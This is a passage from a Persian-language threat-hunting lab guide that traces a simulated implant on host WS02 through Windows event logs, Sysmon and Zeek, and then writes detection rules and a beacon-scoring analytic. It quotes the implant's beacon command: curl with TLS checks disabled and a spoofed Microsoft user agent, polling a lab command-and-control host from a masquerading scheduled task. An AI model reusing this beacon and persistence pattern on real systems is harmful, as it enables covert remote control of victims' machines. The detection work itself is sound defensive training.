- ‏`-A "Microsoft-Delivery-Optimization/10.0"` : User-Agent جعلی که شبیه سرویس واقعی Delivery Optimization است. داخل TLS است، پس Zeek آن را نمی‌بیند.
- ‏`id=%COMPUTERNAME%` : شناسه‌ی قربانی در URL.
- مالک فایل Administrators است چون یک admin آن را ساخته.

‏pivot به logon session سازنده. Discover، archives :

```text
agent.name:WS02 and data.win.system.eventID:4624 and data.win.eventdata.targetLogonId:"0x3e1f2a7"
```

نتیجه‌ی نمونه : 4624 در 2027-03-10 09:08:31، `targetUserName` ‏it.admin، `logonType` ‏2 (تعاملی)، `ipAddress` ‏`-`.
یعنی کسی پشت کنسول WS02 با حساب it.admin وارد شد و چهار دقیقه بعد task را ساخت.
در Sysmon 1 همان دقیقه، PID ‏7312 ‏`schtasks.exe` است و parent آن، PID ‏5520، ‏`powershell.exe`. با `clientProcessId` و `parentProcessId` در 4698 می‌خواند.

در یک مشتری، این‌جا می‌پرسی : «it.admin، چهارشنبه 09:08 پشت WS02 بودی؟»
در lab، ground truth همان کاشتن است. ولی hunt را مثل واقعی ببند.

‏verdict : true positive (شبیه‌سازی). persistence با masquerading و ارتباط شبکه‌ای منظم.
این‌جا hunt متوقف می‌شود و incident response شروع می‌شود (L2-01). hunter پرونده را تحویل می‌دهد، task را پاک نمی‌کند. پاک کردن evidence را از بین می‌برد و ممکن است مهاجم را خبردار کند.

#### Act

- ‏hunt record : ‏`H-2027-001`، قالب `L3-01-hunt-record-template.md`. خلاصه در بخش 3.6.
- ‏detection : سه rule در `L3-01-wazuh-rules.xml` :

| ‏rule | ‏level | منطق | چرا این شکل |
|---|---|---|---|
| ‏103100 | 10 | ‏4698 که `Command` آن script ‏(`.cmd`، `.bat`، `.vbs`، `.js`، `.wsf`، `.hta`، `.ps1`) است یا از `\ProgramData\` یا `\PerfLogs\` اجرا می‌شود | ‏gap ‏101725 را می‌بندد بدون تکرار آن |
| ‏103101 | 12 | فرزند 103100 : تکرار کمتر از 30 دقیقه | ‏persistence با تماس مکرر |
| ‏103102 | 8 | ‏4698 با نام شامل Microsoft، Edge، OneDrive، Windows یا Google، و `Author` به شکل `DOMAIN\user` | ‏masquerading. ‏FP محتمل؛ level پایین‌تر |

- تست : همان event بالا را با `wazuh-logtest` بده (بخش 3.6).
- ‏Sigma : همین منطق در `L3-01-sigma-rules.yml` برای SIEM‌های دیگر.
- تحویل : ticket به IR با شماره‌ی INC-2027-009 (فرض این فصل). hunt record لینک می‌شود.

### 3.4 Hunt 2 ‏(H-2027-002) : جفت‌های نادر parent و child

نوع PEAK : baseline. time box : یک روز، سه‌شنبه 2027-03-16.
این hunt عمداً بعد از hunt 1 است، ولی hunter آن را **بدون** نگاه به نتیجه‌ی hunt 1 شروع می‌کند. اگر hunt 2 هم به WS02 رسید، دو مسیر مستقل همدیگر را تأیید کرده‌اند.

#### Prepare

موضوع : در baseline hunt فرضیه‌ی تنگ نداری. سؤال این است : «رابطه‌ی parent و child عادی در این محیط چیست، و چه چیزی بیرون آن است؟»
تقریباً هر تکنیک اجرا یک رابطه‌ی parent و child غیرعادی می‌سازد : Office به shell (L1-07)، WmiPrvSE به cmd، services به cmd، Task Scheduler به script.

‏data dictionary برای Sysmon 1 در Wazuh :

| ‏field | معنی | مقدار عادی | مقدار مشکوک |
|---|---|---|---|
| ‏`data.win.eventdata.image` | مسیر کامل process تازه | ‏System32، Program Files | ‏ProgramData، Users، Temp، share |
| ‏`data.win.eventdata.originalFileName` | نام داخل PE | برابر نام فایل | متفاوت با نام فایل (rename) |
| ‏`data.win.eventdata.commandLine` | ‏command line کامل | – | ‏`-enc`، `-k`، URL، مسیر Temp |
| ‏`data.win.eventdata.parentImage` | مسیر parent | ‏explorer، services، svchost | ‏Office، WmiPrvSE، w3wp به shell |
| ‏`data.win.eventdata.parentCommandLine` | ‏command line ‏parent | برای svchost : `-k <group> -p -s <service>` | – |
| ‏`data.win.eventdata.user` | حساب process | کاربر یا SYSTEM | ‏SYSTEM برای ابزار کاربری |
| ‏`data.win.eventdata.integrityLevel` | ‏Low، Medium، High، System | ‏Medium برای کاربر | ‏System برای curl و ping |
| ‏`data.win.eventdata.parentUser` | حساب parent، از schema 4.82 به بعد | – | تفاوت با user |

فرضیه‌ی باز (ABLE شل‌تر، چون baseline hunt است) :

| جزء | مقدار |
|---|---|
| ‏Actor | – |
| ‏Behavior | هر تکنیک اجرا که رابطه‌ی parent و child نادر بسازد : T1059، T1047، T1053.005، T1569.002 |
| ‏Location | ‏WS01 و WS02 (peer)، DC01 جدا |
| ‏Evidence | جفت normalize شده‌ی `parentImage → image` با prevalence 1 در peer group، یا جفتی که در baseline نبوده |

#### Execute، گام 1 : نگاه اول در Wazuh dashboard

‏Discover روی `wazuh-archives-*`، همان بازه :

```text
data.win.system.providerName:"Microsoft-Windows-Sysmon" and data.win.system.eventID:1 and agent.name:(WS01 or WS02)
```

- ‏`providerName` لازم است. event ID ‏1 در channel‌های دیگر هم هست.
- در فهرست field‌ها روی `data.win.eventdata.parentImage` کلیک کن. dashboard پنج مقدار پرتکرار را از **نمونه‌ی 500 سند اول** نشان می‌دهد، نه از کل داده. برای long tail بی‌فایده است.

‏Visualize، Data Table، source ‏`wazuh-archives-*`، همان query :

- ‏Metrics : Unique Count روی `agent.name`، و Count.
- ‏Buckets : Split rows، Terms روی `data.win.eventdata.parentImage`، size 100. بعد Split rows، Terms روی `data.win.eventdata.image`، size 100.
- در جدول، روی ستون Unique Count کلیک کن تا صعودی شود.

این برای نگاه اول خوب است، ولی دو محدودیت دارد :

- ‏size 100 در 100 یعنی حداکثر 10,000 ردیف، و terms فقط پرتکرارهای هر سطح را می‌آورد. جفت نادر زیر یک parent پرتکرار ممکن است در جدول نباشد.
- ‏normalization ندارد. `C:\Users\m.ahmadi\...\Teams.exe` و `C:\Users\s.rahimi\...\Teams.exe` دو ردیف می‌شوند.

#### Execute، گام 2 : composite aggregation در Dev Tools

```json
GET wazuh-archives-4.x-*/_search
{
  "size": 0,
  "query": { "bool": { "filter": [
    { "term": { "data.win.system.providerName": "Microsoft-Windows-Sysmon" } },
    { "term": { "data.win.system.eventID": "1" } },
    { "terms": { "agent.name": ["WS01", "WS02"] } },
    { "range": { "timestamp": { "gte": "2027-03-08T08:00:00Z", "lt": "2027-03-15T08:00:00Z" } } } ] } },
  "aggs": {
    "pairs": {
      "composite": {
        "size": 1000,
        "sources": [
          { "parent": { "terms": { "field": "data.win.eventdata.parentImage" } } },
          { "image":  { "terms": { "field": "data.win.eventdata.image" } } }
        ]
      },
      "aggs": { "hosts": { "cardinality": { "field": "agent.name" } } }
    }
  }
}
```

- ‏composite همه‌ی ترکیب‌ها را دقیق برمی‌گرداند، صفحه به صفحه. پاسخ یک `after_key` دارد؛ آن را در `"after"` درخواست بعدی بگذار تا صفحه‌ی بعد بیاید.
- ‏`cardinality` روی `agent.name` همان prevalence است. cardinality تقریبی است، ولی برای اعداد کوچک (زیر 3000 به‌طور پیش‌فرض) عملاً دقیق است.
- ‏composite را نمی‌شود بر اساس sub-aggregation مرتب کرد. مرتب‌سازی را بیرون انجام بده.

تکه‌ای از پاسخ نمونه :

```json
"buckets": [
  { "key": { "parent": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\curl.exe" },
    "doc_count": 474, "hosts": { "value": 1 } },
  { "key": { "parent": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\PING.EXE" },
    "doc_count": 478, "hosts": { "value": 2 } },
  { "key": { "parent": "C:\\Windows\\System32\\svchost.exe", "image": "C:\\Windows\\System32\\cmd.exe" },
    "doc_count": 481, "hosts": { "value": 2 } }
]
```

همین سه ردیف یک درس دارند :
‏`svchost → cmd` روی هر دو host هست، پس prevalence 2. `cmd → PING` هم 2.
فقط `cmd → curl` یکتاست.
اگر به `svchost → cmd` نگاه می‌کردی، task کاشته‌شده پشت task‌های عادی پنهان می‌ماند.

#### Execute، گام 3 : stacking کامل با اسکریپت

روی SRV-LNX01. اسکریپت composite را صفحه‌به‌صفحه می‌خواند، normalize می‌کند و prevalence را حساب می‌کند :

```bash
export WAZUH_INDEXER=https://10.10.10.50:9200 WAZUH_USER=hunt_ro
read -rs WAZUH_PASS && export WAZUH_PASS
python3 /cases/tools/L3-01-hunt-stack.py pairs \
  --index 'wazuh-archives-4.x-*' --from 2027-03-08T08:00:00Z --to 2027-03-15T08:00:00Z \
  --peer-group workstations=WS01,WS02 --with-parent-cmd --max-prevalence 1 --insecure \
  --out /cases/hunt/H-2027-002/pairs-tail.tsv
```

- ‏`hunt_ro` : یک کاربر فقط‌خواندنی روی indexer. با `admin` hunt نکن؛ یک اشتباه در Dev Tools می‌تواند index را پاک کند. ساختن نقش read-only در Wazuh indexer را در بخش 10.2 آورده‌ام.
- ‏`--with-parent-cmd` : برای parent‌های `svchost.exe` نام سرویس را از `-s <service>` در `parentCommandLine` جدا می‌کند و به کلید اضافه می‌کند : `svchost.exe[Schedule]`. این یک dimension ارزان است که بسیار جدا می‌کند.
- ‏`--insecure` : certificate خودامضای lab. در مشتری CA را با `--ca` بده.
- ‏password از `read -rs` می‌آید، نه از خط فرمان.

خروجی نمونه :

```text
window 2027-03-08T08:00:00Z .. 2027-03-15T08:00:00Z  events=31420  pairs=377
group workstations: hosts=2  unique_pairs=377  tail(prev<=1)=58
prev events host  parent                                    image                                       first_seen            last_seen
1    474    WS02  c:\windows\system32\cmd.exe               c:\windows\system32\curl.exe                2027-03-10T09:15:47Z  2027-03-15T07:46:03Z
1    474    WS02  c:\windows\system32\svchost.exe[schedule] c:\windows\system32\cmd.exe                 2027-03-10T09:15:00Z  2027-03-15T07:45:01Z
1    6      WS01  c:\windows\explorer.exe                   c:\windows\system32\mstsc.exe               2027-03-09T10:12:40Z  2027-03-12T13:30:11Z
1    3      WS01  c:\windows\system32\svchost.exe[schedule] c:\windows\system32\defrag.exe              2027-03-14T02:00:00Z  2027-03-14T02:00:00Z
1    2      WS01  c:\program files\7-zip\7zfm.exe            c:\windows\system32\notepad.exe             2027-03-11T08:21:09Z  2027-03-11T08:22:30Z
1    1      WS02  c:\windows\system32\msiexec.exe           c:\windows\system32\cmd.exe                 2027-03-13T11:02:44Z  2027-03-13T11:02:44Z
...   (52 more rows; full list in pairs-tail.tsv)
```

خواندن خروجی :

- ردیف 2 با `--with-parent-cmd` جدا شد : `svchost.exe[schedule] → cmd.exe` فقط روی WS02. روی WS01 همان `svchost → cmd` از سرویس دیگری بود (در نمونه، یک task ویندوزی با action ‏`cmd.exe`).
- ردیف 1 و 2 هر کدام 474. یعنی هر بار که Task Scheduler یک cmd ساخته، آن cmd یک curl ساخته. نسبت یک‌به‌یک یعنی خودکار است، نه انسان.
- ردیف 3 : it.admin از WS01 با RDP به DC01 رفته. کار admin، با 4624 ‏logonType 10 روی DC01 در همان دقیقه‌ها قابل تأیید.
- ردیف 4 : همان task ‏CHG-2027-022 که یکشنبه 02:00 اجرا شد. جالب است : `svchost[schedule] → defrag.exe` روی WS02 نیست؟ task پیش‌فرض `ScheduledDefrag` معمولاً هنگام idle اجرا می‌شود و در این 7 روز روی WS02 اجرا نشده. پس prevalence 1 لزوماً یعنی «فقط این host این رفتار را دارد» نیست؛ گاهی یعنی «فقط این host در این پنجره آن را انجام داد».
- ردیف 6 : یک نصب MSI روی WS02 که custom action آن `cmd.exe` ساخته. با Application log ‏(MsiInstaller، event 11707 یا 1033) و نام محصول تأیید کن.

‏conditional rarity : اسکریپت با `--children-of 'c:\windows\system32\cmd.exe'` همه‌ی فرزندان یک parent را با سهمشان می‌دهد :

```text
parent c:\windows\system32\cmd.exe  (group workstations, 1,466 children)
share  events host(s)    image
32.6%  478    WS01,WS02  c:\windows\system32\ping.exe
32.3%  474    WS02       c:\windows\system32\curl.exe
14.9%  219    WS01,WS02  c:\windows\system32\conhost.exe
...
```

‏`curl.exe` یک‌سوم همه‌ی فرزندان cmd در کل peer group است و همه روی یک host. این عدد به‌تنهایی برای escalate کافی نیست، ولی برای اولویت کافی است.

#### Execute، گام 4 : pivot روی کاندید

‏Discover، archives :

```text
agent.name:WS02 and data.win.system.eventID:1 and data.win.eventdata.image:*\\curl.exe
```

یکی از 474 event، خلاصه :

```json
{
  "timestamp": "2027-03-14T21:15:48.106+0000",
  "agent": { "id": "004", "name": "WS02" },
  "data": { "win": {
    "system": { "providerName": "Microsoft-Windows-Sysmon", "eventID": "1", "computer": "WS02.corp.internal" },
    "eventdata": {
      "utcTime": "2027-03-14 21:15:47.903",
      "processGuid": "{6f3c1a2b-acd3-67d4-9c1e-000000003a00}", "processId": "7044",
      "image": "C:\\Windows\\System32\\curl.exe", "originalFileName": "curl.exe",
      "commandLine": "curl.exe  -sk -A \"Microsoft-Delivery-Optimization/10.0\" -o nul --max-time 15 https://cdn-sync.l301lab.test/v1/poll?id=WS02",
      "currentDirectory": "C:\\Windows\\system32\\",
      "user": "NT AUTHORITY\\SYSTEM", "logonId": "0x3e7", "integrityLevel": "System",
      "hashes": "SHA256=...",
      "parentProcessGuid": "{6f3c1a2b-acc1-67d4-9b1e-000000003a00}", "parentProcessId": "6120",
      "parentImage": "C:\\Windows\\System32\\cmd.exe",
      "parentCommandLine": "C:\\Windows\\system32\\cmd.exe /c \"C:\\ProgramData\\Microsoft\\EdgeUpdate\\Health\\edgehealth.cmd\"",
      "parentUser": "NT AUTHORITY\\SYSTEM"
    }
  } }
}
```

‏field به field :

- ‏`utcTime` ‏21:15:47.903 و `timestamp` ‏21:15:48.106 : زمان رخداد روی host و زمان رسیدن به Wazuh. برای timeline اولی را استفاده کن.
- ‏`user` ‏SYSTEM، `logonId` ‏`0x3e7` (همیشه SYSTEM)، `integrityLevel` ‏System : یک ابزار خط فرمان شبکه با بالاترین دسترسی.
- ‏`commandLine` : `-k` و UA جعلی. دو فاصله بعد از `curl.exe` در نمونه عمدی است؛ cmd گاهی command line را این‌طور می‌سازد. regex‌ها را با `\s+` بنویس.
- ‏`parentCommandLine` : ‏`cmd.exe /c "<path>.cmd"`. شکل دقیق command line ای که Task Scheduler برای action ‏`.cmd` می‌سازد را در lab تأیید نکرده‌ام (بخش 10.4). نکته‌ی پایدار : parent ِ cmd، ‏svchost با `-s Schedule` است.
- ‏`parentProcessGuid` : با آن به Sysmon 1 خود cmd ‏pivot کن و parent او را ببین.

‏process tree یک اجرا، از ‏ProcessGuid‌ها :

```text
svchost.exe  PID 1452  -k netsvcs -p -s Schedule        (SYSTEM, since boot 2027-03-12 03:11:58)
└─ cmd.exe   PID 6120  /c "C:\ProgramData\Microsoft\EdgeUpdate\Health\edgehealth.cmd"   21:15:00.433
   ├─ PING.EXE PID 3388  ping -n 48 127.0.0.1                                          21:15:00.512
   └─ curl.exe PID 7044  -sk -A "Microsoft-Delivery-Optimization/10.0" ... /v1/poll?id=WS02   21:15:47.903
```

- فاصله‌ی شروع cmd تا curl ‏47.4 ثانیه است، تقریباً `ping -n 48`. در هر اجرا این فاصله بین 0 و 119 ثانیه است.
- ‏PID ‏1452 برای svchost ‏Schedule از boot ‏2027-03-12 ثابت است. قبل از آن PID دیگری داشت. PID را بدون زمان boot به‌عنوان شناسه استفاده نکن.

‏verdict : همان true positive ‏H-2027-001، از مسیر مستقل. hunt 2 چیزی تازه هم داد : الگوی رفتاری قابل rule.

#### Act

| ‏rule | ‏level | منطق |
|---|---|---|
| ‏103110 | 8 | ‏Sysmon 1 با `originalFileName` ‏`curl.exe` و `-k` یا `--insecure` |
| ‏103111 | 12 | ‏Sysmon 1 که parent آن svchost با `-s Schedule` است و command line آن script از ProgramData، Users\Public، PerfLogs یا Temp را اجرا می‌کند |
| ‏103112 | 5 | ‏analytic زمان‌بندی‌شده : جفت parent و child که در 7 روز گذشته دیده شده ولی در 7 روز قبل از آن نبوده |

‏103112 ‏real-time نیست. اسکریپت هر شب روی SRV-LNX01 اجرا می‌شود :

```bash
# crontab -e برای کاربر analyst روی SRV-LNX01
15 2 * * * /usr/bin/python3 /cases/tools/L3-01-hunt-stack.py pairs --index 'wazuh-archives-4.x-*' --relative-days 7 --baseline-days 7 --new-only --with-parent-cmd --insecure --jsonl-out /var/log/l301/new-pairs.jsonl 2>>/var/log/l301/new-pairs.err
```

- ‏`--relative-days 7 --baseline-days 7 --new-only` : پنجره‌ی فعلی 7 روز اخیر، baseline ‏7 روز قبل از آن، و فقط جفت‌هایی که در baseline نبودند.
- ‏`--jsonl-out` : یک خط JSON برای هر جفت تازه، با کلید `l301.type` برابر `new_pair`.
- ‏agent ‏Wazuh روی SRV-LNX01 (agent 003) این فایل را با یک بلوک `localfile` و `log_format` ‏`json` می‌خواند. بلوک در سربرگ `L3-01-wazuh-rules.xml` است و به agent.conf گروه `linux` اضافه می‌شود.
- ‏password ‏indexer در cron : از یک فایل با مجوز 600 خوانده می‌شود (`--pass-file`)، نه از crontab.
- این analytic تازه‌ها را می‌گیرد، نه همه‌ی نادرها. هر صبح Tier 2 فهرست را مرور می‌کند.

### 3.5 Hunt 3 ‏(H-2027-003) : beaconing

نوع PEAK : model-assisted (M-ATH). مدل این‌جا یک امتیاز آماری ساده و قابل توضیح است، و RITA از L2-05 به‌عنوان نظر دوم.
‏time box : یک روز، چهارشنبه 2027-03-17.

#### Prepare

فرضیه (ABLE) :

| جزء | مقدار |
|---|---|
| ‏Actor | هر implant با C2 روی HTTP یا HTTPS |
| ‏Behavior | ‏T1071.001 ‏(Web Protocols)، T1573 ‏(Encrypted Channel) |
| ‏Location | همه‌ی host‌های 10.10.10.0/24، به هر مقصد |
| ‏Evidence | جفت مبدأ و مقصد و پورت با فاصله‌ی منظم (MAD کوچک نسبت به median)، اندازه‌ی ثابت، پوشش شبانه‌روزی، و مقصدی که host‌های کمی به آن وصل‌اند |

داده : Zeek conn و ssl و dns در so01، 7 روز. دو مسیر : Hunt برای نگاه اول، Zeek خام روی ANL01 برای آمار.
‏gap شناخته‌شده : ترافیک داخل attacker segment و ترافیک WAN ‏FW01 ‏mirror نمی‌شود (as-built، محدودیت 8). C2 ای که از FW01 بیرون برود در این lab نیست.

#### Execute، گام 1 : Hunt در Security Onion

‏SOC، Hunt، بازه‌ی 2027-03-08 08:00 تا 2027-03-15 08:00 (UTC را در تنظیمات کاربر SOC چک کن) :

```text
event.dataset:conn AND source.ip:"10.10.10.0/24" AND NOT destination.ip:"10.10.10.0/24" | groupby source.ip destination.ip destination.port
```

- ‏`source.ip:"10.10.10.0/24"` : Elasticsearch روی field نوع ip، CIDR را می‌فهمد.
- ‏`groupby` با سه field : یک جدول با هر ترکیب و تعداد.
- ‏Hunt به‌طور پیش‌فرض تعداد محدودی ردیف نشان می‌دهد؛ عدد rows را در پایین جدول بالا ببر.

نتیجه‌ی نمونه :

| ‏Count | ‏source.ip | ‏destination.ip | ‏destination.port |
|---|---|---|---|
| 474 | 10.10.10.22 | 10.10.99.5 | 443 |

یک ردیف.
در lab اینترنت بسته است، پس egress تقریباً خالی است. همین یک ردیف کافی است تا نگران شوی.
در مشتری، همین query هزاران ردیف می‌دهد. برای همین مدل لازم است.

دو query دیگر برای context :

```text
event.dataset:ssl AND destination.ip:"10.10.99.5" | groupby source.ip ssl.server_name
event.dataset:dns AND dns.query.name:*l301lab.test | groupby source.ip dns.query.name
```

نتیجه‌ی نمونه :

```text
Count  source.ip     ssl.server_name
474    10.10.10.22   cdn-sync.l301lab.test

Count  source.ip     dns.query.name
474    10.10.10.22   cdn-sync.l301lab.test
```

- هر اتصال یک DNS query دارد، چون TTL رکورد 60 ثانیه و فاصله‌ی beacon بیشتر از آن است (همان نکته‌ی L2-05).
- ‏DNS از WS02 به DC01 است. Zeek در DNS، client واقعی را می‌بیند چون mirror روی کل LAN است.
- نام field‌های `ssl.server_name` و `dns.query.name` را BASE-05 و L1-05 استفاده کرده‌اند؛ هر دو را در SO خودت با یک رکورد چک کن.

#### Execute، گام 2 : Zeek خام به ANL01

روی so01 :

```bash
sudo tar -C /nsm/zeek/logs -czf /tmp/so01-zeek-H2027003.tgz 2027-03-08 2027-03-09 2027-03-10 2027-03-11 2027-03-12 2027-03-13 2027-03-14 2027-03-15
sha256sum /tmp/so01-zeek-H2027003.tgz
```

روی ANL01 :

```bash
mkdir -p /cases/hunt/H-2027-003/zeek && cd /cases/hunt/H-2027-003
scp analyst@10.10.10.60:/tmp/so01-zeek-H2027003.tgz . && sha256sum so01-zeek-H2027003.tgz
tar -xzf so01-zeek-H2027003.tgz -C zeek && chmod -R a-w zeek
```

- نام پوشه‌های روزانه را با `sudo ls /nsm/zeek/logs/` روی so01 تأیید کن (همان یادداشت L2-05).
- دو hash باید یکی باشند.
- بعد از انتقال، `/tmp/so01-zeek-H2027003.tgz` را روی so01 پاک کن. داده‌ی شبکه‌ی کل LAN است.

#### Execute، گام 3 : امتیاز beacon

```bash
python3 /cases/tools/L3-01-beacon-hunt.py --zeek /cases/hunt/H-2027-003/zeek \
  --from 2027-03-08T08:00:00Z --to 2027-03-15T08:00:00Z --scope egress --internal 10.10.10.0/24
```

- ‏`--scope egress` : فقط مبدأ داخلی و مقصد بیرون از `--internal`. پیش‌فرض.
- ‏`--internal` : شبکه‌ی داخلی. برخلاف RITA پیش‌فرض، 10.10.99.0/24 را «بیرونی» حساب می‌کند چون فقط 10.10.10.0/24 داخلی اعلام شده (L2-05 بخش 2.6، تله‌ی RITA).
- اسکریپت `conn.*.log` و `conn.*.log.gz` را در همه‌ی زیرپوشه‌ها می‌خواند، JSON یا TSV.

خروجی نمونه :

```text
window 2027-03-08T08:00:00Z .. 2027-03-15T08:00:00Z  conns_read=1,284,906  pairs_scored=1  min_conns=24
score  src           dst          port proto conns  hours  med_int  mad   mad/med  gaps>3x  size_share  med_orig  med_resp  dst_prev
0.96   10.10.10.22   10.10.99.5   443  tcp   474    119    900s     34s   0.038    1        0.97        781       1638      1
```

ستون‌ها :

| ستون | معنی | این ردیف |
|---|---|---|
| ‏score | ‏0.4 × نظم فاصله + 0.3 × ثبات اندازه + 0.3 × پوشش ساعتی | 0.96 |
| ‏conns | تعداد اتصال در پنجره | 474 |
| ‏hours | ساعت‌های دارای اتصال، از کل ساعت‌های بین اولین و آخرین اتصال | 119 از 119 |
| ‏med_int، mad | ‏median فاصله‌ها و MAD آن‌ها | ‏900 ثانیه، 34 ثانیه |
| ‏mad/med | هر چه کوچک‌تر، منظم‌تر | 0.038 |
| ‏gaps>3x | فاصله‌های بیشتر از سه برابر median | ‏1 : همان 2027-03-12 03:00 |
| ‏size_share | سهم اتصال‌هایی که `orig_bytes` آن‌ها در ±10% ‏median است | 0.97 |
| ‏med_orig، med_resp | ‏median بایت ارسالی و دریافتی | 781 و 1638 |
| ‏dst_prev | چند host داخلی به این مقصد و پورت وصل شده‌اند | 1 |

- ‏median دقیقاً 900 : trigger هر 15 دقیقه است و تأخیر تصادفی 0 تا 119 ثانیه دو طرف هر فاصله را جابه‌جا می‌کند. میانگین تغییر نمی‌کند، پراکندگی زیاد می‌شود.
- ‏mad/med حدود 0.04 : با jitter حدود ±13% هنوز بسیار منظم.
- ‏gaps>3x برابر 1 : فاصله‌ی حدود 1,800 ثانیه در ساعت 03 روز 2027-03-12. با دفتر lab می‌خواند (Proxmox خاموش بود). trigger ساعت 03:00 از دست رفت و task در 03:15 دوباره اجرا شد.
- ‏474 : از 09:15 روز 10 مارس تا 07:45 روز 15 مارس، 475 trigger هست و یکی از دست رفته.

حالا مدل را روی همه‌ی ترافیک بزن، تا FP‌ها را ببینی :

```bash
python3 /cases/tools/L3-01-beacon-hunt.py --zeek /cases/hunt/H-2027-003/zeek \
  --from 2027-03-08T08:00:00Z --to 2027-03-15T08:00:00Z --scope all --internal 10.10.10.0/24 --top 8
```

```text
score  src           dst          port proto conns  hours  med_int  mad   mad/med  gaps>3x  size_share  med_orig  med_resp  dst_prev
0.99   10.10.10.30   10.10.10.10  123  udp   590    168    1024s    0s    0.000    0        1.00        48        48        4
0.99   10.10.10.50   10.10.10.10  123  udp   590    168    1024s    0s    0.000    0        1.00        48        48        4
0.99   10.10.10.60   10.10.10.10  123  udp   590    168    1024s    0s    0.000    0        1.00        48        48        4
0.99   10.10.10.40   10.10.10.10  123  udp   589    168    1024s    0s    0.000    0        1.00        48        48        4
0.96   10.10.10.22   10.10.99.5   443  tcp   474    119    900s     34s   0.038    1        0.97        781       1638      1
0.71   10.10.10.21   10.10.10.10  389  tcp   1913   168    203s     148s  0.729    0        0.41        412       1288      3
0.68   10.10.10.22   10.10.10.10  389  tcp   1877   168    207s     151s  0.729    0        0.40        409       1301      3
0.52   10.10.10.10   10.10.10.2   53   udp   8122   168    44s      38s   0.864    0        0.18        71        187       1
```

- چهار ردیف اول chrony به DC01 است : poll ‏2^10 = 1024 ثانیه، NTP همیشه 48 بایت. امتیاز «کامل»، و کاملاً بی‌خطر.
- ستون `dst_prev` برای NTP برابر 4 است : چهار host همین رفتار را دارند. beacon یک مهاجم معمولاً روی یک یا دو host است.
- ‏LDAP به DC01 : refresh ‏GPO هر 90 دقیقه با تأخیر تصادفی تا 30 دقیقه، به‌علاوه‌ی هزار کار دیگر روی 389. نظم کم، امتیاز متوسط.
- ‏DC01 به FW01 روی 53 : forwarding ‏DNS. نامنظم.
- ردیف WS02 بین NTP‌ها و LDAP است. اگر فقط بالاترین امتیاز را نگاه می‌کردی، اول چهار FP را بررسی می‌کردی.

درس : امتیاز مدل ترتیب بررسی را تعیین می‌کند، نه verdict را. یک ستون prevalence و یک allowlist مستند (NTP به DC01) بیشتر از هر وزن‌دهی کمک می‌کند.
اسکریپت `--allow 'udp/123->10.10.10.10'` را می‌پذیرد. allowlist را در hunt record با دلیل بنویس.

#### Execute، گام 4 : انتساب به process

شبکه می‌گوید کدام host. host می‌گوید کدام process.
‏Wazuh، Discover، archives :

```text
agent.name:WS02 and data.win.system.eventID:22 and data.win.eventdata.queryName:"cdn-sync.l301lab.test"
```

نتیجه‌ی نمونه : 474 event، همه با `data.win.eventdata.image` برابر `C:\Windows\System32\curl.exe`.

- ‏Sysmon 22 ‏(DNSEvent) نام، نتیجه و process را دارد. `queryResults` برابر `::ffff:10.10.99.5;` یا `10.10.99.5;` است؛ شکل دقیق را در event خودت ببین.
- اگر ‏sysmon-modular این نام را exclude کرده بود، این query خالی بود. آن‌وقت به Sysmon 3 (اگر برای curl فعال است) یا به زمان‌بندی 200 و 201 در TaskScheduler تکیه می‌کردی.

همبستگی زمانی، سه منبع، یک اجرا :

| زمان (UTC) | منبع | رخداد |
|---|---|---|
| 21:15:00.412 | ‏TaskScheduler 200، WS02 | ‏action ‏task شروع شد |
| 21:15:00.433 | ‏Sysmon 1، WS02 | ‏cmd.exe ‏PID 6120 |
| 21:15:47.903 | ‏Sysmon 1، WS02 | ‏curl.exe ‏PID 7044 |
| 21:15:47.911 | ‏Sysmon 22، WS02 | ‏curl.exe نام cdn-sync.l301lab.test را پرسید |
| 21:15:47.913 | ‏Zeek dns، so01 | ‏10.10.10.22 به 10.10.10.10، همان نام |
| 21:15:47.958 | ‏Zeek conn و ssl، so01 | ‏10.10.10.22 به 10.10.99.5:443، SNI همان نام، duration ‏0.081 ثانیه |
| 21:15:48.051 | ‏TaskScheduler 201، WS02 | ‏action تمام شد، ResultCode 0 |

ساعت‌ها با هم می‌خوانند چون همه از DC01 زمان می‌گیرند (L1-03 بخش 2.8). اگر اختلاف چند ثانیه‌ای دیدی، اول زمان را چک کن، نه فرضیه را.

نظر دوم با RITA : اگر ANL01 ‏RITA ‏L2-05 را دارد، همین Zeek را import کن (بدون `--rolling`، چون log قدیمی است) و config همان L2-05 را که 10.10.99.0/24 را از internal_subnets بیرون می‌برد استفاده کن. انتظار : همین جفت در بالای beacon‌ها. اگر RITA و اسکریپت با هم اختلاف داشتند، اختلاف را در hunt record بنویس؛ این خودش اطلاعات است.

‏verdict : true positive (شبیه‌سازی)، همان task. ‏hunt 3 مسیر سوم مستقل بود.

#### Act

- ‏detection : beacon را با یک rule ‏real-time روی یک event نمی‌شود گرفت. نظم یک ویژگی آماری روی چند روز است.
- ‏analytic زمان‌بندی‌شده : `L3-01-beacon-hunt.py` هر شب روی ANL01 روی Zeek روز قبل و 6 روز قبل‌تر اجرا می‌شود، با `--jsonl-out`. agent ‏Wazuh روی ANL01 (agent 006، اختیاری از L2-05) فایل را می‌خواند و rule ‏103120 ‏(level 10) برای امتیاز 0.90 یا بیشتر با `dst_prev` حداکثر 2 و خارج از allowlist ‏fire می‌کند.
- اگر ANL01 ‏agent ندارد، خروجی را به SRV-LNX01 بفرست و همان بلوک `localfile` را آن‌جا بگذار.
- ‏gap : C2 از FW01 دیده نمی‌شود. یک ticket مهندسی برای mirror کردن interface ‏LAN ‏FW01 یا ارسال filterlog پذیرفته‌شده (pass) ثبت شد.

### 3.6 هم‌گرایی، تحویل و آزمون rule‌ها

سه hunt، سه روش، یک host :

```mermaid
flowchart LR
  H1["H-2027-001<br/>stacking task‌ها<br/>prevalence 1 + پرچم‌ها"] --> T["WS02<br/>MicrosoftEdgeUpdateTaskMachineHealth"]
  H2["H-2027-002<br/>جفت نادر cmd → curl<br/>svchost[Schedule] → cmd"] --> T
  H3["H-2027-003<br/>beacon امتیاز 0.96<br/>به 10.10.99.5:443"] --> T
  T --> IR["تحویل به IR<br/>INC-2027-009"]
```

یادداشت تحویل به IR، همان چیزی که در ticket می‌نویسی :

```text
From: hunt team (H-2027-001/002/003)        To: IR on-call        2027-03-17 15:40 UTC
Host: WS02 (10.10.10.22), agent 004
Finding: scheduled task \MicrosoftEdgeUpdateTaskMachineHealth (SYSTEM, every 15 min) runs
  C:\ProgramData\Microsoft\EdgeUpdate\Health\edgehealth.cmd -> curl.exe -k to cdn-sync.l301lab.test
